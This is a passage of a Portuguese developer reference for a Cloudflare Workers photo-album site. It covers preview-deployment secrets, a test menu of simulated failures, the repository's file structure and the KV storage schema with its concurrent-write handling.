2. **Segredos das prévias — no build, sincronizados a cada push.** Ainda em *Settings*, seção **Build**:
   - **Build configuration → Preview command**: `npm run previa` (o *Build command* fica vazio). É o `scripts/previa-publica.mjs`: ele roda o `npx wrangler preview` com os segredos abaixo (`--secrets-file`), e eles entram na mesma implantação que o código;
   - **Variables and secrets** (as do build, não as de runtime): cada segredo da tabela com o prefixo `PREVIA_`, como *secret*.

   Toda prévia, nova ou já existente, sai de cada build com os valores atuais. Trocou um valor — ou o próprio comando: o próximo push de cada PR (ou *Retry build*) já leva; mudar a configuração não dispara build nenhum. O log do build mostra só os nomes, nunca os valores.

   **Para conferir se pegou:** no `/api/healthz` da prévia, `config.signing` fica `true` — o script sempre leva um `SIGNING_SECRET`, então `false` quer dizer que ele não rodou (o *Preview command* não está como `npm run previa`, ou o build é de antes da troca). No log do build, as linhas do script começam com `[prévia]`.

   Por que não a configuração base de prévias do painel (*Settings → Variables and secrets → Previews Base*): ela só vale na **criação** de cada prévia — mudar depois não chega às que já existem — e o valor de um segredo não se lê de volta, então não há como copiá-lo para elas. Foi o que se viu na estreia: a prévia do PR #236 nasceu só com o `ADMIN_PASSWORD`.

   | No build | Na prévia? | Por quê |
   | --- | --- | --- |
   | `PREVIA_ADMIN_PASSWORD` | **sim** — pode ser uma senha só da prévia | o KV da prévia começa vazio; é com ela que se entra no painel da prévia pela primeira vez |
   | `PREVIA_SIGNING_SECRET` | **opcional** — sem ele, o build gera um novo a cada publicação; nunca o de produção | nonce de página e token de formulário da prévia não podem valer em produção. O gerado muda a cada push: o que foi emitido antes (vale 2 h) deixa de valer depois — recarregue a página. Para um fixo, `openssl rand -base64 48` |
   | `PREVIA_RESEND_API_KEY` | **uma própria da prévia, ou nenhuma** — nunca a de produção | para testar os e-mails (saem com "[PRÉVIA]"). O endereço da prévia é público no PR e o Turnstile dela é o de teste: com a chave de produção, qualquer pessoa gastaria a franquia do site |
   | `PREVIA_ADMIN_EMAIL` | sim, o mesmo | alertas da prévia chegam a você, marcados |
   | `PREVIA_GOOGLE_DRIVE_API_KEY` | sim, a mesma | para testar a galeria própria |
   | `TURNSTILE_SECRET_KEY` | **não** | a prévia usa as chaves de teste (ver acima) |
   | `KUMA_PUSH_URL`, `CF_ANALYTICS_TOKEN` | **não** | a prévia os ignora de qualquer jeito |

   O mínimo para testar tudo é `PREVIA_RESEND_API_KEY`, `PREVIA_ADMIN_EMAIL` e `PREVIA_GOOGLE_DRIVE_API_KEY`: o `SIGNING_SECRET` o build gera, e o `ADMIN_PASSWORD` pode vir da configuração base (ele só precisa existir quando a prévia nasce). Só esses cinco sobem; outro `PREVIA_*` é ignorado com aviso no log. O script não apaga: tirar um `PREVIA_*` do build não tira o segredo de uma prévia que já o recebeu — para isso, `npx wrangler preview secret delete <NOME> --name <prévia>`.

3. **Encher a prévia com os seus projetos.** No painel de **produção**, *Ajustes → Baixar backup JSON*. Na prévia, entre em `/dashboard` com o `ADMIN_PASSWORD` da prévia e use *Ajustes → Restaurar backup* com esse arquivo. Os projetos e as categorias entram; os pedidos de remoção e o registro de consentimento, não (ver acima). O KV de prévia é um só para todas as prévias: basta fazer isto uma vez.

### O menu "Testes" da faixa

A faixa amarela tem um botão **Testes ▾**. Ele abre duas coisas diferentes — e a diferença importa:

**Simulações** valem **só neste navegador** (um cookie por simulação, 30 dias) e não mexem em dado nenhum. Elas trocam, só naquela requisição, a peça que se quer ver falhando — a chave do Turnstile, a do Resend, um KV que recusa, um portão que diz "lotado". Do roteador para dentro o código é o de produção, inteiro: o que aparece na tela é o que o site faz quando aquilo acontece de verdade. Com alguma ligada, a faixa mostra quantas (no celular, um número; no computador, a lista) e o menu ganha **Voltar tudo ao normal**.

| Simulação | Opções | Para testar |
| --- | --- | --- |
| **Turnstile** | passa · pede a caixa · bloqueia no navegador · passa no navegador e o servidor recusa · script bloqueado (bloqueador de anúncio) | o código por e-mail, o caminho sem JavaScript, as mensagens de recusa, o login recusado |
| **E-mail** | sai de verdade · **tudo para o dono** · o envio falha · sem e-mail configurado | *Tudo para o dono*: todo e-mail vai para o `ADMIN_EMAIL`, com o destinatário original no assunto (`[PRÉVIA → fulano@…]`) — dá para testar a confirmação de um pedido ou o código por e-mail com **qualquer endereço inventado**, sem escrever para ninguém de fora (e sem esbarrar no limite de 3 códigos/hora por endereço). *O envio falha*: o Resend recebe uma chave que ele recusa (401) — os avisos de "e-mail não saiu". *Sem e-mail*: os caminhos de "não configurado" |
| **Portão do Drive** | normal · **lotado** | toda tentativa pelo Turnstile (ou sem JavaScript) ouve "muita gente acessando agora": a contagem na tela, as 5 novas tentativas sozinhas e, no fim, a oferta do código por e-mail — que continua funcionando, como num evento de verdade |
| **Banco de dados** | normal · KV: leitura falha · KV: gravação falha · D1: o registro de consentimento falha | as degradações: página de projeto servida da última cópia boa, painel "temporariamente indisponível", pedido de remoção que segue só por e-mail, foto liberada mesmo sem o registro de aceite (com alerta ao dono) |
| **Google Drive (galeria própria)** | normal · a API recusa a chave · sem chave | as telas de erro e de "falta conectar" da galeria |
| **Velocidade** | normal · lenta | cada ação do site (`/api/…`) demora 3 s a mais: os "carregando", os botões travados contra o duplo toque |

Um limite honesto do *KV: leitura falha*: a página de projeto tem dois degraus de cópia (RETOMADA §5.8) — a do isolate e a da Cache API. A documentação da Cloudflare só garante a Cache API em **domínio próprio**; numa prévia no `workers.dev` conte só com o primeiro. Com o isolate frio, a prévia pode mostrar a página de erro onde produção mostraria a cópia.

**Ações** mudam o estado **desta prévia** e pedem o **painel aberto** (sessão de admin) — o link da prévia vale para qualquer pessoa, e estas mexem em dados. Voltam para a mesma página com o menu aberto e um aviso do que aconteceu.

- **Contar minhas visitas de novo** — apaga o cookie de visita (`fv_<slug>`) de cada projeto: a próxima visita conta (esta não pede o painel; só mexe no seu navegador).
- **Gerar 90 dias de métricas de exemplo** — troca as métricas da prévia por uma série inventada e determinística (ritmo semanal, pico na semana depois de cada projeto, os três modos do portão), para ver os gráficos sem esperar meses. É a mesma série do `npm run verifica:painel`.
- **Apagar as métricas desta prévia** — zera contadores e série.
- **Zerar os limites deste aparelho** — os limites por IP (login, formulários, portão do Drive, código por e-mail), para repetir um teste sem esperar a janela. O **teto diário de códigos por e-mail** (40) continua valendo: mas é contado em cada prévia, separado de produção; por isso a chave do Resend da prévia não pode ser a de produção.

E **Esta prévia**: a versão do site, a etiqueta ou o id da versão publicada e a hora, mais o atalho para o `/api/healthz` dela.

Tudo isto existe **só** com `AMBIENTE = "previa"`: em produção as rotas `/__previa/…` são o 404 de sempre, e nenhuma linha de `src/previa.js` roda (`tests/previa.test.js`, primeira seção). O roteiro `npm run verifica:previa` passa por cada parte no celular e no computador.

### No dia a dia

- Abra a URL do comentário do Workers Builds no PR. Cada push atualiza a mesma prévia.
- Migração nova de D1 num PR: aplique também no banco da prévia antes de testar — `node scripts/d1-migrate.mjs fotos-consent-previa migrations` (com `CLOUDFLARE_API_TOKEN` e `CLOUDFLARE_ACCOUNT_ID` no ambiente).
- **Cota:** a escrita no KV da prévia conta nas **mesma franquia de escritas de KV da conta** que produção usa. Testar à vontade num dia de evento não é boa ideia.
- Prévias antigas: `npx wrangler preview delete --name <prévia>` (ou pelo painel). O plano gratuito permite 100 prévias por Worker.
- A versão sem tráfego que o `deploy.yml` sobe no merge continua existindo e continua com os dados de produção — ela não é a prévia de PR.

---

## Estrutura de arquivos

```
fotos/
├── README.md               ← o que o site faz, em resumo
├── docs/REFERENCIA.md      ← este arquivo
├── TODO.md                 ← pendências em aberto (entregue sai de lá; histórico no git)
├── CHANGELOG.md            ← o que mudou em cada versão (a v2.0.0 é a primeira com número)
├── SECURITY.md             ← política de segurança, escopo, invariantes p/ contribuir
├── LEGAL.md                ← termos, licença de uso das fotos
├── package.json            ← scripts dev/deploy/lint/test; engines.node >= 22
├── eslint.config.js        ← flat config; lint cobre src/ e tests/
├── wrangler.toml           ← config do Worker, bindings KV + D1, cron diário
├── migrations/
│   ├── 0001_consent.sql    ← tabela D1 image_use_consent (log de consentimento)
│   ├── 0002_access_type.sql← coluna access_type + declaração por tipo de acesso
│   ├── 0003_galeria_snapshot.sql ← foto durável da lista do Drive (galeria)
│   ├── 0004_galeria_apagadas.sql ← fotos apagadas recentemente (30 dias)
│   ├── 0005_busca_foto.sql ← o que a Rekognition leu em cada foto (texto, coisas, moderação)
│   ├── 0006_galeria_sumidas_pendentes.sql ← fotos sumidas da pasta que ainda faltam conferir
│   ├── 0007_acesso.sql     ← evento só para aprovados: pedidos, pessoas, aparelhos e a lista de nomes
│   ├── 0008_acesso_auto.sql ← aprovação automática e os quadros guardados do pedido
│   └── 0009_controle_email.sql ← e-mails e domínios autorizados por projeto (#136)
├── docs/
│   ├── *.md                ← os outros guias; para que serve cada um está na tabela do README
│   ├── healthz-contrato.json ← o contrato do /api/healthz que o status.lucafchala.com lê
│   ├── PAINEL.md           ← o painel por dentro: seções, blocos, cada ação e o endpoint dela, o card de evento, o formulário, como verificar
│   └── legal/              ← pacote de conformidade LGPD (fonte da verdade dos textos)
│       ├── README.md       ← índice + nota "Redigido com auxílio de IA, sem revisão jurídica" + porte do agente
│       ├── ROPA.md         ← registro das operações (art. 37)
│       ├── RIPD.md         ← relatório de impacto / DPIA (art. 38)
│       ├── LIA.md          ← teste de legítimo interesse (art. 10)
│       ├── politica-de-retencao.md
│       ├── transferencia-internacional.md
│       ├── direitos-do-titular.md
│       ├── plano-resposta-incidentes.md
│       ├── politica-seguranca-informacao.md
│       ├── termo-autorizacao-uso-imagem.md
│       ├── declaracao-de-acessibilidade.md
│       └── checklist-conformidade.md
├── scripts/
│   ├── build-legal-docs.mjs ← empacota os .md em src/content/legal-docs.js (npm run build:legal)
│   ├── build-fonts.mjs      ← empacota fonts/*.woff2 em src/content/fonts.js (npm run build:fonts)
│   ├── build-vendor.mjs     ← empacota vendor/ em src/content/vendor.js, com o hash no nome publicado (npm run build:vendor)
│   ├── build-icons.mjs      ← rasteriza src/content/icon-svg.js em PNG (src/content/icons.js, npm run build:icons)
│   ├── verifica-navegador.mjs ← roteiro no Chromium contra o wrangler dev (npm run verifica:navegador)
│   ├── verifica-evento.mjs  ← véspera de evento: portão do Drive (429, e-mail, álbum restrito sem Turnstile) e fotos por aparelho no Chromium, sem wrangler (npm run verifica:evento)
│   ├── verifica-galeria.mjs ← galeria própria no Chromium: grade, resolução por aparelho, rede ruim, zoom, downloads exatos, "Salvar no Fotos" no iPhone, favoritas, vídeo, "Pedir remoção" (npm run verifica:galeria)
│   ├── verifica-painel.mjs  ← o painel logado no Chromium, por aparelho (iPhone, Android, computador): criar, editar, ocultar, pedido de remoção (inclusive os feitos pela galeria, com foto e as duas decisões), métricas, trocar a senha, backup, Ajustes não salvos, sessão expirada no meio de uma edição, excluir, layout, foco e alvos de toque, escritas no KV (npm run verifica:painel)
│   ├── verifica-envio.mjs   ← o envio pelo site no Chromium (celular), contra o Worker de verdade e o Google simulado: escolher, agrupar por dia, partes, rede caindo, recarregar e retomar, duplicata, passe recusado, 401 atrasado (npm run verifica:envio)
│   ├── verifica-previa.mjs  ← a faixa e o menu "Testes" da prévia de PR no Chromium (celular e computador): portão lotado, banco fora, e-mail para o dono, métricas de exemplo (npm run verifica:previa)
│   ├── qr-no-node.mjs       ← lê no Node o QR que o roteiro do painel baixa (PNG e SVG), sem canvas do navegador (#302)
│   ├── vigia-csp.mjs        ← o vigia de CSP dos cinco roteiros: qualquer mensagem de CSP no console reprova, e uma página-canário prova que o vigia enxerga e a política bloqueia (#126)
│   ├── worker-local.mjs     ← o `src/index.js` de verdade num servidor HTTP local: KV e Durable Objects em memória, Turnstile e Resend interceptados, outros hosts recebem 599 (o harness de docs/VERIFICACAO.md §2)
│   ├── node-com-workers.mjs ← gancho do Node (`--import`) que troca `cloudflare:workers` pelo dublê de tests/stubs/, para rodar o `src/index.js` fora do workerd
│   ├── smoke.sh             ← ~50 checagens (mais as de segredo com --expect-configured); roda contra wrangler dev, preview ou produção (npm run smoke)
│   ├── fonte-do-preload.mjs ← acha no HTML a fonte pré-carregada; o smoke e o tests/smoke.test.js usam o mesmo
│   ├── deploy-duplicado.mjs ← o deploy.yml pula um push repetido do mesmo commit (#186)
│   ├── build-min.mjs        ← esbuild: galeria, galeria-extra e painel em src/content/min.js (npm run build:min)
│   ├── aplica-crons.mjs     ← o deploy confere e aplica pela API os crons do wrangler.toml
│   ├── previa-publica.mjs   ← publica a prévia do PR com os segredos do build (npm run previa)
│   ├── previa-permanente.mjs ← publica a prévia permanente, outro Worker (npm run previa:permanente)
│   ├── olha-producao.mjs    ← abre a produção no Chromium depois de cada deploy, celular e computador (npm run olha:producao)
│   ├── verifica-celular.mjs ← álbum e evento em 5 telas de celular e no navegador de app (npm run verifica:celular)
│   ├── verifica-novidades.mjs ← busca pelo rosto com câmera, baixar tudo e o resto das novidades do álbum (npm run verifica:novidades; à mão)
│   ├── axe.mjs              ← axe-core injetado pelos roteiros: acessibilidade automática
│   ├── mede-velocidade.mjs / mede-visualizador.mjs ← medições à mão do painel e do visualizador
│   ├── rosto-indexa.mjs     ← o indexador da busca pelo rosto, no GitHub Actions (docs/ROSTO.md)
│   ├── video-leve.mjs       ← gera as versões leves dos vídeos, no GitHub Actions
│   ├── og/                  ← o cartão de compartilhamento do álbum
│   ├── audita-dependencias.mjs ← o portão do npm audit na CI
│   ├── d1-migrate.mjs       ← aplica/RETOMA as migrações do D1 e distingue "já estava" de "esquema quebrado"
│   └── verifica-shell-dos-workflows.py ← bash -n em cada `run:` dos workflows; recusa `${{ inputs.* }}` neles
├── .github/
│   └── workflows/
│       ├── deploy.yml      ← CI: lint, tipos e testes → migrações D1 → versão sem tráfego → promoção → smoke em produção (reverte se reprovar) → tag
│       ├── checks.yml      ← CI: lint, tipos, testes, cobertura, bundle dry-run, sintaxe do shell
│       ├── olha-producao.yml ← depois de cada Deploy verde, abre a produção no Chromium; não reverte nada (#135)
│       ├── rosto.yml       ← o indexador de rostos, disparado pelo Worker ou à mão
│       ├── video-leve.yml  ← versões leves dos vídeos, à mão
│       ├── ensaio-de-carga.yml ← o ensaio de carga contra a prévia, à mão
│       ├── previa-permanente.yml ← reserva do Workers Builds para a prévia permanente
│       └── security.yml    ← CI: npm audit (scripts/audita-dependencias.mjs), dependency-review e invariantes de segurança
├── fonts/                  ← Inter variável (WOFF2, subset latin) + OFL.txt — a licença exige que vá junto
├── vendor/
│   └── photoswipe/         ← PhotoSwipe 5.4.4 (MIT) byte a byte do npm + LICENSE; versão e integridade no README.md de lá
├── tests/                  ← Vitest: suíte `unit` (node) e `workers` (workerd). Os principais:
│   ├── index.test.js       ← backup/restore, normalizeEventFields, cronStale, auditSite
│   ├── drive-gate.test.js  ← handleDriveLink (cada recusa do gate + nonce de página), handlePerfBeacon, toCount
│   ├── kv.test.js          ← rate limit, getEvents/saveEvents, resiliência a KV corrompido
│   ├── utils.test.js       ← escape, toHttps/safeUrl, slug, datas, hash de senha, os 5 sendXEmail()
│   ├── healthz.test.js     ← handleHealthz, scheduled(), login (rate-limit/cookie), render de /sobre e /equipamentos
│   ├── healthz-contrato.test.js ← o healthz de verdade contra docs/healthz-contrato.json, nos dois sentidos
│   ├── d1-migrate.test.js  ← o que o retomador de migração aceita e, sobretudo, o que ele RECUSA
│   ├── rendered-pages.test.js ← HTML das páginas públicas e do painel, incluindo os pares cliente/servidor
│   ├── scripts-embutidos.test.js ← lint e tsc dos <script> que as páginas emitem (tipos em helpers/scripts-embutidos.d.ts)
│   ├── security.test.js    ← CSRF, CSP, tokens assinados, CSV, EXIF, sessão, markdown e páginas legais
│   ├── fonts.test.js       ← módulo de fontes gerado × arquivos em fonts/, rota /fonts/, CSP
│   ├── galeria.test.js     ← galeria própria: quem vê (público, passe, em breve), ocultar, Drive API, cache, proxy de download que não é aberto
│   ├── painel.test.js      ← o card de evento idêntico no servidor e no navegador (inclusive depois do bundle do deploy), a estrutura do painel, os selos e o formulário em blocos
│   ├── metricas.test.js    ← série por dia no Counter (balde, poda, remove), GET /api/metrics/diario e a contagem do modo de entrada no portão
│   ├── metricas-painel.test.js ← as contas dos gráficos de Métricas, tiradas do script da página e executadas no node
│   ├── previa.test.js      ← a camada da prévia: produção intocada, faixa, noindex, Turnstile de teste até o siteverify, [PRÉVIA] no e-mail, cada simulação e ação do menu "Testes"
│   ├── vendor.test.js      ← módulo vendorizado gerado × arquivos em vendor/, hash no nome, licença
│   ├── smoke.test.js       ← cada valor que o scripts/smoke.sh exige, conferido contra o Worker (#181)
│   ├── deploy-duplicado.test.js ← a regra do push repetido, o script contra uma API falsa e o deploy.yml
│   └── workers/            ← suíte no workerd de verdade (Durable Objects, KV e D1 reais)
└── src/
    ├── index.js            ← entrada do Worker: roteador e cron. Reexporta os handlers, que moram nos `rota-*.js` (#255)
    ├── rota-paginas.js     ← home, página do projeto, espera do lançamento, /api/recentes e /api/destaque
    ├── rota-galeria.js     ← a galeria própria: página, índice, download, vídeo, números, ajuda
    ├── rota-galeria-dono.js ← capa, faixa, data e fotos ocultas, mudadas de dentro da galeria
    ├── galeria-acesso.js   ← `podeVerGaleria` e o passe de 12 h do portão do Drive
    ├── rota-foto.js        ← a rota /f/<id>/<largura> (cache e R2 em foto-rota.js)
    ├── copia-diaria.js     ← a cópia automática dos projetos, categorias e contas, e as rotas dela
    ├── foto-copias.js      ← endereço assinado da foto, cópias da oculta no R2 e a faxina diária
    ├── rota-drive.js       ← o portão do Drive: link com aceite, código por e-mail, cliques
    ├── rota-entrada.js     ← controle por projeto (senha, código, lista) e `portaoDoProjeto`
    ├── rota-previa.js      ← prévia com senha e editora (`temPrevia`, `temEditora`)
    ├── rota-acesso.js      ← evento só para aprovados: cadeado, pedido, página de quem aprova
    ├── rota-busca.js / busca-regras.js ← busca pelo rosto e por texto e as rotas do indexador; onde cada busca está ligada
    ├── rota-envio.js       ← envio de fotos pelo site
    ├── rota-aviso.js       ← aviso de fotos novas: inscrição e cron
    ├── rota-dominio.js     ← o domínio próprio do álbum
    ├── aceite.js           ← grava um aceite de texto no registro de consentimento
    ├── rota-ocultas.js     ← as fotos ocultas num projeto só: a lista e a decisão, em Pedidos
    ├── rota-pedidos.js     ← suporte e pedidos de remoção (público e painel)
    ├── rota-login.js       ← página, login, saída e senha do painel
    ├── rota-projetos.js    ← projetos, agenda e categorias no painel
    ├── rota-pastas.js      ← pastas do Drive, fotos para capa, sumidas e QR no painel
    ├── rota-metricas.js    ← métricas, relatório do cliente e beacon de desempenho
    ├── respostas.js        ← html/JSON/redirecionamento/erros, corpo da requisição, sessão do painel, Turnstile e tokens assinados
    ├── estaticos.js        ← manifestos, ícones, fontes, imagem "em breve" e PhotoSwipe
    ├── sitemap.js          ← sitemaps, robots.txt, llms.txt, security.txt, GPC e o IndexNow do cron
    ├── saude.js            ← autoteste, /api/healthz, batimento do Kuma e relatórios de CSP
    ├── backup.js           ← backup (v3) e restauração (v1 a v3)
    ├── consentimento.js    ← registro de consentimento no D1: colunas, hash dos Termos, CSV e retenção
    ├── projeto-regras.js / senha-previa.js ← regras de campo do projeto; formato e conferência da senha da prévia
    ├── utils.js            ← getEvents/saveEvents, hash, sessão, rate-limit, e-mails, TERMS_VERSION
    ├── gravacao.js         ← gravar a lista de projetos e as contas sem apagar o que o outro gravou (a versão, a vez e a nova tentativa)
    ├── security.js         ← cabeçalhos, CSP, CSRF, tokens HMAC, política de senha, honeypot
    ├── drive.js            ← cliente da Drive API da galeria própria: lista a pasta, mapeia erros, URLs do lh3 e do original
    ├── counters.js         ← Durable Objects: Counter (totais + série por dia, poda) e RateLimiter (janela fixa, balde de fichas e a vez de gravar)
    ├── indexnow.js         ← aviso ao IndexNow (Bing, Yandex…): manda só o que entrou ou saiu, chave pública em /<chave>.txt, só com INDEXNOW = "ligado"
    ├── previa.js           ← a camada da prévia de PR (faixa, noindex, menu "Testes": simulações e ações) — só com AMBIENTE = "previa"
    ├── config.js           ← constantes compartilhadas, limites e VERSAO
    ├── snapshot.js         ← foto durável da última listagem do Drive (D1)
    ├── sumiram.js          ← compara cada releitura da pasta com a anterior: fotos que sumiram
    ├── limpa-navegador.js  ← a resposta de quem sai (painel, festa, projeto fechado): uma página que limpa o navegador e segue, nunca um redirecionamento
    ├── sem-posicao.js      ← tira a posição do GPS da foto baixada (EXIF e XMP; JPEG, HEIC, AVIF e formatos TIFF)
    ├── titular.js          ← o que o site guarda sobre uma pessoa, por nome, e-mail ou telefone, e a resposta pronta (LGPD, art. 18)
    ├── voltaram.js         ← o arquivo removido a pedido que alguém manda de novo: o envio recusa, a releitura oculta
    ├── ao-lado.js          ← a versão da foto nas pastas "Para o Instagram" e "Só os vídeos" do projeto
    ├── nomes.js            ← nomes amigáveis nos downloads
    ├── data-download.js    ← a foto baixada entra no rolo do celular no dia do download
    ├── foto-rota.js        ← /f/<id>/<largura>: as miniaturas pelo próprio site, com cópia no R2
    ├── mesma-foto.js       ← onde mais está o mesmo arquivo: a remoção a pedido vale para as cópias
    ├── r2-limite.js        ← o teto de espaço do R2 que o site se impõe
    ├── video-leve.js       ← escolhe a versão leve de cada vídeo
    ├── controle.js         ← senha, código por e-mail e pedido por projeto (#136), validade (#441)
    ├── acesso.js / acesso-prova.js ← evento só para aprovados e a confirmação do rosto
    ├── rosto.js / saidas.js ← busca pelo rosto; quem saiu dela e o fim do índice
    ├── busca.js            ← busca nas fotos por texto e coisas, e a moderação
    ├── aws.js              ← chamada assinada (SigV4) à Rekognition
    ├── disparo.js          ← quando o indexador de rostos roda: o que mudou em cada álbum, e a chamada ao GitHub Actions
    ├── rele-albuns.js      ← relê no Drive, pelo cron, as pastas que ninguém abriu na última hora
    ├── envio.js            ← envio de fotos pelo site até a pasta do Drive (docs/ENVIO.md)
    ├── pedido-de-fora.js   ← o pedido que chegou sem a foto: o dono registra o de WhatsApp ou indica qual é
    ├── pedidos.js          ← pedidos de remoção, um por chave no KV (#198)
    ├── avisoautor.js       ← aviso por e-mail ao autor de uma foto
    ├── aviso.js            ← aviso de fotos novas no celular (Web Push)
    ├── contas.js / rota-contas.js ← a prestação de contas: as regras do dinheiro (puro) e as rotas /contas e /api/contas
    ├── pix.js / qr.js      ← o código do Pix e o gerador de QR, sem dependência
    ├── previa-permanente.js ← a entrada do Worker da prévia permanente; produção não o importa
    ├── content/
    │   ├── legal-docs.js   ← GERADO por scripts/build-legal-docs.mjs — não editar à mão
    │   ├── fonts.js        ← GERADO por scripts/build-fonts.mjs — não editar à mão
    │   ├── min.js          ← GERADO por scripts/build-min.mjs — não editar à mão
    │   ├── icon-svg.js     ← o SVG dos ícones, a fonte do icons.js
    │   ├── og-entrenos.js, icone-entrenos-png.js ← o cartão e o ícone do álbum
    │   ├── icons.js        ← GERADO por scripts/build-icons.mjs — não editar à mão
    │   └── vendor.js       ← GERADO por scripts/build-vendor.mjs — não editar à mão
    └── ui/
        ├── gallery.js      ← HTML da galeria pública /
        ├── event.js        ← HTML da página de projeto /<slug>
        ├── dashboard.js    ← HTML do login e do painel admin /dashboard
        ├── galeria.js      ← HTML + script da galeria própria /galeria/<slug> (grade, visualizador, downloads, ocultar)
        ├── galeria-extra.js ← segundo arquivo da galeria: os downloads (folha, ZIP, lotes, fila)
        ├── baixar-modo.js / zip-store.js ← como baixar muitas fotos em cada aparelho; o escritor de ZIP
        ├── galeria-indice.js ← índice da galeria por capítulos
        ├── album.js        ← a página especial do álbum
        ├── indice-comum.js ← peças comuns ao índice simples e ao álbum
        ├── enviar.js       ← "Mandar suas fotos"
        ├── acesso.js / entrada.js ← o cadeado do evento da turma; a entrada de projeto com senha, código ou pedido
        ├── aguarde.js / em-breve.js ← a contagem do lançamento; o domínio do álbum antes de existir projeto
        ├── numeros.js / ajuda.js / botao-ajuda.js ← "a turma em números" e a ajuda do álbum
        ├── contas.js       ← HTML da prestação de contas pública /contas
        ├── destaque.js     ← a faixa e o cartão grande do álbum lançado
        ├── motivos-remocao.js ← os motivos de um pedido de remoção, iguais nos dois formulários
        ├── navegador-embutido.js ← aviso para quem abre dentro do Instagram e afins
        ├── relatorio.js    ← relatório do projeto para o cliente (#439)
        ├── erro.js         ← páginas de erro
        ├── script-asset.js ← script grande servido como arquivo imutável
        ├── support.js      ← HTML da página de suporte /suporte
        ├── privacy.js      ← HTML da Política de Privacidade /privacidade
        ├── terms.js        ← HTML dos Termos de Uso /termos
        ├── legal.js        ← HTML da Central de Transparência /legal
        ├── doc.js          ← HTML de cada documento legal /legal/<slug>
        ├── markdown.js     ← renderizador de markdown (escapa antes de formatar)
        ├── about.js        ← HTML de /sobre
        └── gear.js         ← HTML de /equipamentos
```

Tamanhos aproximados (dez/2026), os maiores: `content/fonts.js` ~367 KB, `ui/dashboard.js` ~351 KB, `content/min.js` ~214 KB, `ui/galeria.js` ~198 KB, `content/legal-docs.js` ~214 KB, `utils.js` ~185 KB. Tudo cabe folgadamente no limite de 10 MB do Workers script.

---

## Modelo de dados (KV)

Tudo vive numa única instância de KV (`binding = "FOTOS"`). Chaves usadas:

| Chave | Conteúdo | Quem escreve |
| --- | --- | --- |
| `events` | JSON: array com **todos** os eventos. O número da versão vai no metadata (`{rev}`, v6.19.10) | só `saveEvents()`, chamada pelas rotas que mudam um projeto (o painel, a galeria do dono e da editora, a decisão de um pedido de remoção, o restore) |
| `admin_password` | String no formato `pbkdf2:<iter>:<saltHex>:<hashHex>` (ou SHA-256 legado, migrado no próximo login) | `handleLogin` (primeiro login com `ADMIN_PASSWORD`), `handleChangePassword` |
| `admin_session:<token>` | JSON `{v, createdAt, lastSeen, fp}` com `expirationTtl` ≤ 24 h (o valor legado `"valid"` é recusado e apagado desde o #197) | `handleLogin` ao sucesso; `verifySession` renova `lastSeen` a cada 10 min; deletada no logout |
| `admin_sessions_corte` | ISO do instante do "Sair dos outros aparelhos": derruba toda sessão criada antes dele, com `expirationTtl` de 25 h (passadas as 24 h do teto, não há mais o que cortar) | `handleRevokeOtherSessions` (antes da varredura) |
| `removal_request:<id>` | JSON: **uma** solicitação de remoção por chave (desde a v2.0, #198 — schema abaixo) | `handleRemovalRequest` (o pedido e, depois dos e-mails, o carimbo do status deles), `handleResolveRequest`, `handleRestoreBackup`; a poda e a migração do cron (`src/pedidos.js`) |
| `removal_requests` | **Legado, some sozinho.** O array único de antes da v2.0. Lido junto com as chaves próprias até o cron diário copiar cada pedido para a sua chave — só então é apagado | ninguém (desde a v2.0); apagado por `migraLegado()` |
| `categories` | JSON: array de nomes de categorias gerenciáveis | `handleCreateCategory`, `handleDeleteCategory` |
| `agenda` | Texto do selo de agenda (até 80 caracteres, uma linha); ausente = sem selo. Lido com cache de 30 s por isolate, mais até 30 s para o KV chegar aos outros locais da Cloudflare (`cacheTtl: 30`): até 1 min. Uma falha de leitura só omite o selo. **Fora do backup** — é uma frase, redigitada em segundos | `handleSaveAgenda` |
| `contas` | A prestação de contas (v6.11.0), um JSON só, com o número da gravação também no metadata: `{rev, publicado, nota, onde, atualizadoEm, lancamentos[], historico[], apagados[]}` (`apagados`: ids que saíram, até 2000, para um backup antigo não os trazer de volta). Valores em centavos; até 1000 lançamentos e as 1500 últimas mudanças (cabe uma importação que troca tudo). **Não guarda nome de doador.** `rev` sobe a cada gravação e evita que uma aba apague o que a outra salvou (409). No backup, seção `contas` | `handleContasAPI`, `handleRestoreBackup` |
| `cron:last` | ISO da última execução do cron diário | `scheduled()` |
| `backup:ultimo` | ISO do último backup baixado — alimenta o lembrete "Último backup" em Ajustes → Dados | `handleGetBackup` (via `registraUltimoBackup`, só depois do arquivo pronto e fora do caminho da resposta) |
| `copia:<AAAA-MM-DD>` | A cópia automática do dia (6.24.0): JSON no formato do backup v3, só com projetos, categorias e contas; metadado `{ projetos }`; **validade de 30 dias** (`COPIA_DIAS`) | `guardaCopiaDoDia` (`src/copia-diaria.js`), no cron das 03:00 UTC; nunca com a lista de projetos vazia |
| `ocultas:so-aqui` | JSON: ids de fotos ocultas num projeto só, que o dono olhou e deixou assim (6.25.0); até 5000 | `handleOcultaTambem` (`src/rota-ocultas.js`) |
| `support-dup:<ip>:<hash>` | `"1"`, TTL 1 h — supressão de mensagem de suporte repetida | `handleSupportRequest` (só depois do envio dar certo) |
| `error-alert:cooldown`, `login-alert:cooldown`, `noscript-sweep-alert:cooldown` | `"1"` com TTL — cooldown dos e-mails de alerta | `sendErrorAlert`, `sendLoginAlert`, `sendNoscriptSweepAlert` |
| `views:<slug>`, `drive_clicks:<slug>` | **Legado, só leitura.** Contadores da era do KV; hoje moram no Durable Object `Counter` e estas chaves só são lidas uma vez, para assentar o valor antigo | ninguém (desde a migração para Durable Objects) |

> O log de consentimento **não** fica no KV — vive no D1 (`image_use_consent`, ver abaixo). Contadores e rate limit também não: são Durable Objects (`Counter`, `RateLimiter` — ver [Métricas](#métricas) e `src/counters.js`).

**Duas mudanças ao mesmo tempo (v6.19.10, #494).** `events` e `contas` são um texto só cada: mudar qualquer coisa é ler tudo, mexer e gravar tudo. O KV não compara antes de gravar, e cada local da Cloudflare guarda uma cópia por até 30 s. Antes, a segunda de duas mudanças quase juntas levava a primeira embora, e as duas telas diziam "salvo". Agora `src/gravacao.js` confere, com um objeto por chave (`RateLimiter`, `versao:events` e `versao:contas`) que sabe o número da última gravação e guarda uma cópia dela:

1. `getEvents(env, true)` lê o KV e o objeto juntos e fica com o mais novo.
2. `saveEvents()` pede a vez dizendo de que versão partiu. Se partiu de uma velha, ou se há alguém gravando, lança `MudouNoMeio` sem gravar nada.
3. O roteador (`insiste`) refaz o pedido do começo em cima da versão nova, por até 9 s. Só se não der, a resposta é 409 dizendo que nada foi salvo.

